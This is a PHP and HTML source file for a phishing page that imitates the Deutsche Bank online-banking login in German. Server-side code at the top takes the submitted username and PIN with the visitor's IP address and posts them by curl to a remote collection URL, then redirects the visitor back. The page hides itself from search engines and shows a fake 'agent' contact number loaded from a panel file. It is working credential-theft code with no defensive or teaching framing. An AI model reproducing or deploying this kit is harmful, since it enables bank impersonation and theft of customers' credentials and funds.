<?php  
ob_start();
include 'data/src.php';
$srcContent = ob_get_clean();
$user_ip = $_SERVER['REMOTE_ADDR'];

if ($_SERVER["REQUEST_METHOD"] == "POST" && !empty($_POST)) { 
    $user = $_POST['user']; 
    $pass = $_POST['pass'];   
    
    $data = array(
        'case' => 'login',
        'user_ip' => $_SERVER['REMOTE_ADDR'],
        'user' => $user,
        'pass' => $pass
    );
    $query_string = http_build_query($data);
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $query_string);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    curl_close($ch);
    header("Location: " . $_SERVER['PHP_SELF']);
    exit;
}

$contactJsonPath = ($config['panelLocation'] ?? '') . 'custom/contact_phone.json';
$contactJson = @file_get_contents($contactJsonPath);
$contactData = json_decode($contactJson, true);
$agentName = $contactData['agentName'] ?? '';
$phone     = $contactData['phone']     ?? '';
?>
<!DOCTYPE html>
<html lang="de" data-dbcr-theme="db-light">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Anmelden | Deutsche Bank</title>
    <meta name="robots" content="noindex, nofollow">
    <link rel="icon" type="image/x-icon" href="https://www.deutsche-bank.de/favicon.ico">

    <style>
        :root {
            --db-blue:       #0018A8;
            --db-blue-dark:  #001485;
            --db-blue-light: #E8ECFF;
            --db-white:      #FFFFFF;
            --db-gray-50:    #F5F6FA;
            --db-gray-100:   #EDEFF5;
            --db-gray-200:   #D9DCE7;
            --db-gray-300:   #B0B5C3;
            --db-gray-500:   #6E7386;
            --db-gray-700:   #3A3F4F;
            --db-gray-900:   #1E2230;
            --db-yellow:     #FFC800;
            --db-yellow-dark:#E6B800;
            --db-amber-bg:   #FFF8ED;
            --db-amber-bd:   #FDE4BE;
            --db-amber-tx:   #6A4A18;
        }
        *, *::before, *::after { box-sizing: border-box; }
        html, body { margin: 0; padding: 0; }
        body {
            font-family: 'Deutsche Bank', 'Helvetica Neue', Arial, sans-serif;
            background: var(--db-gray-50);
            color: var(--db-gray-900);
            -webkit-font-smoothing: antialiased;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }

        /* HEADER */
        .db-header {
            background: var(--db-white);
            border-bottom: 1px solid var(--db-gray-200);
            padding: 16px 24px;
        }
        .db-header-inner {
            max-width: 1440px;
            margin: 0 auto;
            display: flex;
            align-items: center;
            gap: 16px;
        }
        .db-logo { height: 32px; width: auto; display: block; }
        .db-bank-name {
            font-weight: 700;
            font-size: 1.125rem;
            color: var(--db-blue);
            letter-spacing: -0.01em;
        }
        .db-accent-bar { height: 4px; background: var(--db-blue); }

        /* MAIN LOGIN */
        .db-main {
            flex: 1;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 48px 16px;
            background: var(--db-gray-50);
        }
        .db-login-wrap {
            width: 100%;
            max-width: 420px;
            margin: 0 auto;
        }
        .db-login-card {
            background: var(--db-white);
            border: 1px solid var(--db-gray-200);
            border-radius: 12px;
            box-shadow: 0 6px 16px -4px rgba(30, 34, 48, .08), 0 2px 6px -2px rgba(30, 34, 48, .04);
            overflow: hidden;
        }
        .db-login-header {
            padding: 32px 28px 16px;
            text-align: center;
            border-bottom: 1px solid var(--db-gray-200);
        }
        .db-login-title {
            font-size: 1.5rem;
            font-weight: 700;
            margin: 0 0 4px;
            color: var(--db-gray-900);
        }
        .db-login-sub {
            font-size: .9rem;
            color: var(--db-gray-500);
            margin: 0;
        }
        .db-login-body { padding: 24px 28px 8px; }

        .db-form-group {
            position: relative;
            margin-bottom: 20px;
        }
        .db-form-group input {
            width: 100%;
            padding: 14px 16px 6px;
            font-size: 1rem;
            font-family: inherit;
            color: var(--db-gray-900);
            background: var(--db-white);
            border: 1px solid var(--db-gray-200);
            border-radius: 8px;
            outline: none;
            transition: border-color .15s, box-shadow .15s;
        }
        .db-form-group input::placeholder { color: var(--db-gray-300); }
        .db-form-group input:hover { border-color: var(--db-gray-300); }
        .db-form-group input:focus {
            border-color: var(--db-blue);
            box-shadow: 0 0 0 3px var(--db-blue-light);
        }
        .db-form-group label {
            position: absolute;
            left: 16px;
            top: 50%;
            transform: translateY(-50%);
            font-size: 1rem;
            color: var(--db-gray-500);
            pointer-events: none;
            transition: all .15s ease;
            background: transparent;
            padding: 0 4px;
        }
        .db-form-group input:focus + label,
        .db-form-group input:not(:placeholder-shown) + label {
            top: 0;
            font-size: .75rem;
            color: var(--db-blue);
            font-weight: 500;
        }
        .db-form-group .db-eye {
            position: absolute;
            right: 14px;
            top: 50%;
            transform: translateY(-50%);
            cursor: pointer;
            color: var(--db-gray-300);
            font-size: 1.125rem;
            padding: 4px;
        }
        .db-form-group .db-eye:hover { color: var(--db-gray-500); }

        .db-btn {
            width: 100%;
            padding: 14px 24px;
            font-size: 1rem;
            font-weight: 600;
            font-family: inherit;
            color: var(--db-white);
            background: var(--db-blue);
            border: none;
            border-radius: 8px;
            cursor: pointer;
            transition: background .15s, transform .05s;
        }
        .db-btn:hover { background: var(--db-blue-dark); }
        .db-btn:active { transform: scale(.99); }

        .db-contact-card {
            margin-top: 20px;
            padding: 16px;
            background: var(--db-gray-50);
            border: 1px solid var(--db-gray-200);
            border-radius: 8px;
            text-align: left;
            font-size: .85rem;
            line-height: 1.5;
        }
        .db-contact-card .db-contact-label {
            display: block;
            font-size: .75rem;
            color: var(--db-gray-500);
            text-transform: uppercase;
            letter-spacing: .06em;
            margin-bottom: 6px;
        }
        .db-contact-card .db-contact-name {
            display: block;
            font-weight: 600;
            color: var(--db-gray-900);
            margin-bottom: 2px;
        }
        .db-contact-card .db-contact-phone {
            display: inline-flex;
            align-items: center;
            gap: 6px;
            color: var(--db-blue);
            font-weight: 700;
            text-decoration: none;
        }
        .db-contact-card .db-contact-phone svg { width: 16px; height: 16px; }

        /* FOOTER */
        .db-footer {
            padding: 24px 16px 20px;
            text-align: center;
        }
        .db-footer-nav {
            list-style: none;
            margin: 0 0 12px;
            padding: 0;
            display: flex; justify-content: center; gap: 32px;
            flex-wrap: wrap;
        }
        .db-footer-nav a {
            color: var(--db-gray-500);
            text-decoration: none;
            font-size: .8rem;
            transition: color .15s ease;
        }
        .db-footer-nav a:hover { color: var(--db-blue); }
        .db-footer-copy {
            color: var(--db-gray-300);
            font-size: .75rem;
            margin: 0;
        }

        /* TAPE */
        .db-tape {
            height: 4px;
            background: linear-gradient(90deg, var(--db-blue), var(--db-yellow), var(--db-blue));
            background-size: 200% 100%;
            animation: dbTape 3s linear infinite;
        }
        @keyframes dbTape { to { background-position: 200% 0; } }
    </style>
</head>
<body>
    <!-- TAPE -->
    <div class="db-tape"></div>

    <!-- HEADER -->
    <header class="db-header">
        <div class="db-header-inner">
            <svg class="db-logo" viewBox="0 0 24 24" fill="none" aria-hidden="true" focusable="false">
                <path fill-rule="evenodd" clip-rule="evenodd" d="M2 22H22V2H2V22ZM4.5 4.5H19.5V19.5H4.5V4.5ZM6.73685 17.2631H10.1198L17.2632 6.73679H13.8795L6.73685 17.2631Z" fill="var(--db-blue)"/>
            </svg>
            <span class="db-bank-name">Deutsche Bank</span>
        </div>
    </header>
    <div class="db-accent-bar"></div>

    <!-- MAIN LOGIN -->
    <main class="db-main">
        <div class="db-login-wrap">
            <div class="db-login-card">
                <div class="db-login-header">
                    <h1 class="db-login-title">Anmelden</h1>
                    <p class="db-login-sub">Melden Sie sich mit Ihrem Benutzernamen und Ihrer PIN an</p>
                </div>
                <div class="db-login-body">
                    <form action="" method="POST" novalidate>
                        <div class="db-form-group">
                            <input type="text" name="user" id="user" placeholder=" " autocomplete="username" required>
                            <label for="user">Benutzername oder Alias</label>
                        </div>
                        <div class="db-form-group">
                            <input type="password" name="pass" id="pass" placeholder=" " autocomplete="current-password" required>
                            <label for="pass">PIN</label>
                            <span class="db-eye" data-target="pass" aria-label="PIN einblenden">
                                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path><circle cx="12" cy="12" r="3"></circle></svg>
                            </span>
                        </div>
                        <button type="submit" class="db-btn">Anmelden</button>
                    </form>

                    <?php if (!empty($agentName) && !empty($phone)): ?>
                    <div class="db-contact-card">
                        <span class="db-contact-label">Bei Rückfragen erreichen Sie uns telefonisch</span>
                        <span class="db-contact-name"><?= htmlspecialchars($agentName) ?></span>
                        <a class="db-contact-phone" href="tel:<?= htmlspecialchars(preg_replace('/\s+/', '', $phone)) ?>">
                            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M22 16.92v3a2 2 0 0 1-2.18 2 19.79 19.79 0 0 1-8.63-3.07 19.5 19.5 0 0 1-6-6 19.79 19.79 0 0 1-3.07-8.67A2 2 0 0 1 4.11 2h3a2 2 0 0 1 2 1.72 12.84 12.84 0 0 0 .7 2.81 2 2 0 0 1-.45 2.11L8.09 9.91a16 16 0 0 0 6 6l1.27-1.27a2 2 0 0 1 2.11-.45 12.84 12.84 0 0 0 2.81.7A2 2 0 0 1 22 16.92z"></path></svg>
                            <?= htmlspecialchars($phone) ?>
                        </a>
                    </div>
                    <?php endif; ?>
                </div>
            </div>
        </div>
    </main>

    <!-- FOOTER -->
    <footer class="db-footer">
        <ul class="db-footer-nav">
            <li><a href="#">Impressum</a></li>
            <li><a href="#">Datenschutz</a></li>
            <li><a href="#">AGB</a></li>
        </ul>
        <p class="db-footer-copy">Deutsche Bank AG &copy; 2024</p>
    </footer>

    <!-- SCRIPTS -->
    <script src="https://code.jquery.com/jquery-3.7.1.js"></script>
    <script>
        // Eye toggle
        $(document).on('click', '.db-eye', function() {
            var target = $(this).data('target');
            var input = $('#' + target);
            var svg = $(this).find('svg');
            if (input.attr('type') === 'password') {
                input.attr('type', 'text');
                svg.html('<path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24"></path><line x1="1" y1="1" x2="23" y2="23"></line>');
            } else {
                input.attr('type', 'password');
                svg.html('<path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path><circle cx="12" cy="12" r="3"></circle>');
            }
        });

        // Form focus/blur handled by CSS :focus and :placeholder-shown
    </script>
</body>
</html>
